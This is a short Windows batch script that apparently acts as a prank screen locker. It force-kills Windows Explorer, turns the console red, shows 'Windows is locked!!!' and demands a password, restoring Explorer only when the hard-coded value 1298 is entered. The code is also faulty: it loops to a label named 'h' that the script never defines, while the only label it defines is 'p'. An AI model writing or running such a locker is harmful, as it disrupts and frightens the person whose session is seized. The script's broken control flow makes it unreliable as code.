taskkill /im explorer.exe /f >nul

color 0c

echo Windows is locked!!!

echo Enter Pass:

:p

set /p x=

if %x%==1298 (echo win start

start explorer

exit

) else (

echo Error

echo Enter Pass

)

goto h